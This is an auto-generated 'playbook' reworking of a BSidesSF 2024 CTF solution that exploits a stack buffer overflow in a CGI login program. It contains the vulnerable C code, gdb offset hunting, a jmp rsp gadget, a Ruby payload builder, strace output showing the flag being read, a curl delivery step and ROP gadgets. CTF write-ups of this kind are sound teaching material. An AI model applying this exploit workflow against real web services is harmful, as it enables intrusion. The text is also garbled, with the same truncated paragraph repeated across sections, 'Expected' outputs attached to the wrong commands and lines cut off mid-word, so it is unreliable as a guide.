# Imported HTML

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-16C81088BB10701E`
> Repository: BSidesSF/ctf-2024-release
> Original path: cant-give-in-securer/solution/README.md
> Source: https://github.com/BSidesSF/ctf-2024-release/blob/cec10dbf504f0ec5d92672fb51f4dc1299cdca73/cant-give-in-securer/solution/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** CTF 2024 Release
**Difficulty:** 

## Description

First, let's look at the vuln! All three challenges have pretty similar vulnerabilities, but here's what the first looks like: The way CGI works - a fact that I'd forgotten since learning Perl like 20 years ago - is that the headers are processed by Apache and sent to the script as environmental variables, and the body (ie, POST data) is sent on stdin. In that script, we read the Content-Length from a variable, then read that many bytes of the POST body into a static buffer. That's a fairly standard buffer overflow, with the twist that it's in a CGI application! We can demonstrate the issue pretty easily by running the CGI directly (I'm using dd to produce 200 characters without cluttering u

## Concept

First, let's look at the vuln! All three challenges have pretty similar vulnerabilities, but here's what the first looks like: The way CGI works - a fact that I'd forgotten since learning Perl like 20 years ago - is that the headers are processed by Apache and sent to the script as environmental variables, and the body (ie, POST data) is sent on stdin. In that script, we read the Content-Length from a variable, then read that many bytes of the POST body into a static buffer. That's a fairly standard buffer overflow, with the twist that it's in a CGI application! We can demonstrate the issue pretty easily by running the CGI directly (I'm using dd to produce 200 characters without cluttering u

## Objective

Reproduce the documented solution for Imported HTML and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The vulnerability
- Getting the offset
- Getting the offset (command 2)
- Getting the offset (command 3)

## Tools

curl, gdb, objdump, file, strace, docker

## Phases

### analysis: The vulnerability

First, let's look at the vuln! All three challenges have pretty similar vulnerabilities, but here's what the first looks like: The way CGI works - a fact that I'd forgotten since learning Perl like 20 years ago - is that the headers are processed by Apache and sent to the script as environmental variables, and the body (ie, POST data) is sent on stdin. In that script, we read the Content-Length from a variable, then read that many bytes of the POST body into a static buffer. That's a fairly stan

```c
char *strlength = getenv("CONTENT_LENGTH");
if(!strlength) {
 printf("ERROR: Please send data!");
 exit(0);
}

int length = atoi(strlength);
read(fileno(stdin), data, length);

if(!strcmp(data, "password=<REDACTED_SECRET>")) {
 printf("SUCCESS: authenticated successfully!");
} else {
 printf("ERROR: Login failed!");
}
```

**Expected:** $ dd if=/dev/urandom bs=1 count=200 | CONTENT_LENGTH=200 ./auth.cgi
Content-Type: text/plain

[...]
fish: Process 455756, './auth.cgi' from job 1, 'dd if=/dev/urandom bs=1 count=2…' terminated by signal SIGSEGV (Address boundary error)

### analysis: Getting the offset

There are a whole bunch of tools for this, but let's built it by hand! We know that 200 bytes is enough to crash it. Since a memory address is 8 bytes on a 64-bit system, let's create a file that starts with 8 As, 8 Bs, etc. Do this however you like, but I like Ruby: Then run the script in a debugger with that input: Note that we set the CONTENT_LENGTH environmental variable before running the script, then run the binary with run  puts (?A..?Z).to_a.map { |c| c*8 }.join
AAAAAAAABBBBBBBBCCCCCCCCDDDDDDDDEEEEEEEEFFFFFFFFGGGGGGGGHHHHHHHHIIIIIIIIJJJJJJJJKKKKKKKKLLLLLLLLMMMMMMMMNNNNNNNNOOOOOOOOPPPPPPPPQQQQQQQQRRRRRRRRSSSSSSSSTTTTTTTTUUUUUUUUVVVVVVVVWWWWWWWWXXXXXXXXYYYYYYYYZZZZZZZZ

3.1.3 :008 > File.write('/tmp/poc.bin', (?A..?Z).to_a.map { |c| c*8 }.join)
 => 208

**Expected:** (gdb) x/xwg $rsp
0x7fffffffd918: 0x5656565656565656

### analysis: Getting the offset (command 2)

There are a whole bunch of tools for this, but let's built it by hand! We know that 200 bytes is enough to crash it. Since a memory address is 8 bytes on a 64-bit system, let's create a file that starts with 8 As, 8 Bs, etc. Do this however you like, but I like Ruby: Then run the script in a debugger with that input: Note that we set the CONTENT_LENGTH environmental variable before running the script, then run the binary with run < /tmp/poc.bin. The process crashes, so let's see where it crashes

Documented artifact:
$ CONTENT_LENGTH=208 gdb -q ./auth.cgi 
Reading symbols from ./auth.cgi...
(gdb) run < /tmp/poc.bin 
Starting program: /home/ron/projects/ctf/ctf-2024/challenges/cant-give-in/challenge/src/auth.cgi < /tmp/poc.bin
Content-Type: text/plain

Program received signal SIGSEGV, Segmentation fault.
0x000000000040175e in main (argc=1, argv=0x7fffffffdad8) at auth.c:32

**Expected:** (gdb) x/xwg $rsp
0x7fffffffd918: 0x5656565656565656

### analysis: Getting the offset (command 3)

There are a whole bunch of tools for this, but let's built it by hand! We know that 200 bytes is enough to crash it. Since a memory address is 8 bytes on a 64-bit system, let's create a file that starts with 8 As, 8 Bs, etc. Do this however you like, but I like Ruby: Then run the script in a debugger with that input: Note that we set the CONTENT_LENGTH environmental variable before running the script, then run the binary with run  0x40175e

: ret

**Expected:** (gdb) x/xwg $rsp
0x7fffffffd918: 0x5656565656565656

### analysis: Jumping to the stack

The first binary is compiled with all the fun flags: Thanks to -z execstack, an exploit can run code straight from the stack! The easiest way to do that is to find a jmp rsp or call rsp gadget. I always forget the mnemonics, so I use a simple assembly script: That I assemble then disassemble: I compiled the binary with -static, so there should be lots of options: I chose the first, which is actually at 0x4127ca since we want to skip over the 0x41. If we encode that in 64-bit little endian, it'll

Documented artifact:
CFLAGS?=-Wall -fno-stack-protector -no-pie -z execstack -z norelro -static -g

all: auth.cgi

auth.cgi: auth.c
 gcc ${CFLAGS} -o auth.cgi auth.c

clean:
 rm -f *.o auth.cgi

**Expected:** *168 +

+
...
*168 +

+ cc

### analysis: Jumping to the stack (command 2)

The first binary is compiled with all the fun flags: Thanks to -z execstack, an exploit can run code straight from the stack! The easiest way to do that is to find a jmp rsp or call rsp gadget. I always forget the mnemonics, so I use a simple assembly script: That I assemble then disassemble: I compiled the binary with -static, so there should be lots of options: I chose the first, which is actually at 0x4127ca since we want to skip over the 0x41. If we encode that in 64-bit little endian, it'll

```asm
bits 64

call rsp
jmp rsp
```

**Expected:** *168 +

+
...
*168 +

+ cc

### analysis: Jumping to the stack (command 3)

The first binary is compiled with all the fun flags: Thanks to -z execstack, an exploit can run code straight from the stack! The easiest way to do that is to find a jmp rsp or call rsp gadget. I always forget the mnemonics, so I use a simple assembly script: That I assemble then disassemble: I compiled the binary with -static, so there should be lots of options: I chose the first, which is actually at 0x4127ca since we want to skip over the 0x41. If we encode that in 64-bit little endian, it'll

Documented artifact:
$ nasm -o test.bin test.asm
$ ndisasm -b64 test.bin
00000000 FFD4 call rsp
00000002 FFE4 jmp rsp

**Expected:** *168 +

+
...
*168 +

+ cc

### analysis: Weaponization

First, let's create a flag on our local machine so we don't confuse ourselves: Now, what do we want to use for a payload? We can use msfvenom or whatever we want to generate an x64 payload, but in all honesty, that sounds like too much work. I ended up going to my own blog to a challenge from BSidesSF 2021 and grabbed the solution file. I didn't even have to change the path - the necessary code is identical. Here's how we generate our new exploit using the solution.bin file from 2021: Update our

Documented artifact:
ron@ridcully ~ $ sudo mkdir -p /home/ctf/
ron@ridcully ~ $ echo '<REDACTED_FLAG>' | sudo tee /home/ctf/flag.txt
<REDACTED_FLAG>

**Expected:** $ CONTENT_LENGTH=263 strace ./auth.cgi < /tmp/poc.bin 
execve("./auth.cgi", ["./auth.cgi"], 0x7ffe603f3a50 /* 62 vars */) = 0

[...]

read(0, "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"..., 263) = 263
open("/home/ctf/flag.txt", O_RDONLY) = 3
read(3, "<REDACTED_FLAG>\n", 30) = 18
write(1, "<REDACTED_FLAG>\n\0_\276\0\0\0\0\272\0\0\0\0", <REDACTED_FLAG>
_) = 30
exit(0) = ?
+++ exited with 0 +++

### analysis: Weaponization (command 2)

First, let's create a flag on our local machine so we don't confuse ourselves: Now, what do we want to use for a payload? We can use msfvenom or whatever we want to generate an x64 payload, but in all honesty, that sounds like too much work. I ended up going to my own blog to a challenge from BSidesSF 2021 and grabbed the solution file. I didn't even have to change the path - the necessary code is identical. Here's how we generate our new exploit using the solution.bin file from 2021: Update our

Documented artifact:
3.1.3 :007 > File.write('/tmp/poc.bin', ('A'*168)+("\xca\x27\x41\x00\x00\x00\x00\x00")+File.read("/tmp/solution.bin"))
 => 263

**Expected:** $ CONTENT_LENGTH=263 strace ./auth.cgi < /tmp/poc.bin 
execve("./auth.cgi", ["./auth.cgi"], 0x7ffe603f3a50 /* 62 vars */) = 0

[...]

read(0, "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"..., 263) = 263
open("/home/ctf/flag.txt", O_RDONLY) = 3
read(3, "<REDACTED_FLAG>\n", 30) = 18
write(1, "<REDACTED_FLAG>\n\0_\276\0\0\0\0\272\0\0\0\0", <REDACTED_FLAG>
_) = 30
exit(0) = ?
+++ exited with 0 +++

### analysis: Weaponization (command 3)

First, let's create a flag on our local machine so we don't confuse ourselves: Now, what do we want to use for a payload? We can use msfvenom or whatever we want to generate an x64 payload, but in all honesty, that sounds like too much work. I ended up going to my own blog to a challenge from BSidesSF 2021 and grabbed the solution file. I didn't even have to change the path - the necessary code is identical. Here's how we generate our new exploit using the solution.bin file from 2021: Update our

Documented artifact:
$ CONTENT_LENGTH=263 gdb -q ./auth.cgi
Reading symbols from ./auth.cgi...
(gdb) run < /tmp/poc.bin 
Starting program: /home/ron/projects/ctf/ctf-2024/challenges/cant-give-in/challenge/src/auth.cgi < /tmp/poc.bin
Content-Type: text/plain

<REDACTED_FLAG>
_[Inferior 1 (process 465655) exited normally]

**Expected:** $ CONTENT_LENGTH=263 strace ./auth.cgi < /tmp/poc.bin 
execve("./auth.cgi", ["./auth.cgi"], 0x7ffe603f3a50 /* 62 vars */) = 0

[...]

read(0, "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"..., 263) = 263
open("/home/ctf/flag.txt", O_RDONLY) = 3
read(3, "<REDACTED_FLAG>\n", 30) = 18
write(1, "<REDACTED_FLAG>\n\0_\276\0\0\0\0\272\0\0\0\0", <REDACTED_FLAG>
_) = 30
exit(0) = ?
+++ exited with 0 +++

### analysis: Final step

Finally, we need to send it against the server! I run the server with the given Dockerfile, forwarding port 8888: Then send the same file as a POST body to the /cgi-bin/auth.cgi endpoint: Our PoC from last year truncates it a bit, but you get the idea!

```bash
curl --data-binary @/tmp/poc.bin 'http://localhost:8888/cgi-bin/auth.cgi' --output -
<REDACTED_FLAG>
```

**Expected:** ron@ridcully ~/ctf-2024/challenges/cant-give-in/challenge [challenge-cant-give-in]× $ docker build --progress=plain -t test . && docker run -p8888:80 --rm -it test
#0 building with "default" instance using docker driver

#1 [internal] load build definition from Dockerfile
#1 transferring dockerfile: 732B done
#1 DONE 0.0s

#2 [internal] load metadata for docker.io/library/httpd:2.4.58
#2 DONE 0.4s

...

#19 exporting to image
#19 exporting layers done
#19 writing image sha256:4e32fbd578f72b3faa13e0198e0b135366fc7be15cc267ec1d939e9f115364b2 done
#19 naming to docker.io/library/test done
#19 DONE 0.0s
AH00558: httpd: Could not reliably determine the server's fully qualified domain name, using {target_ip}. Set the 'ServerName' directive globally to suppress this message
AH00558: httpd: Could not reliably determine the server's fully qualified domain name, using {target_ip}. Set the 'ServerName' directive globally to suppress this message
[Fri Apr 12 21:16:31.011199 2024] [mpm_event:notice]

### exploitation: Write the shellcode to memory

To write shellcode to memory, I needed some sorta ROP gadget. There are tools for this sorta thing, but I'm too lazy to use the easy way, so I just searched for ret and pressed next until I found one I liked. First, I used this block of code to set rax and rdx to arbitrary values (also rbx, but that didn't matter): Then this to write the value from rax to the memory pointed to by rdx: Thank you, do_dlopen() and _IO_remove_marker(), for having great suffixes! From those two blocks, I created this

Documented artifact:
.text:00000000004696D6 pop rax
.text:00000000004696D7 pop rdx
.text:00000000004696D8 pop rbx
.text:00000000004696D9 retn

**Expected:** .text:0000000000416E10 mov [rdx], rax
.text:0000000000416E13 retn

## Source

- Repository: `BSidesSF/ctf-2024-release`
- Path: `cant-give-in-securer/solution/README.md`
- Commit: `cec10dbf504f0ec5d92672fb51f4dc1299cdca73`
- URL: https://github.com/BSidesSF/ctf-2024-release/blob/cec10dbf504f0ec5d92672fb51f4dc1299cdca73/cant-give-in-securer/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
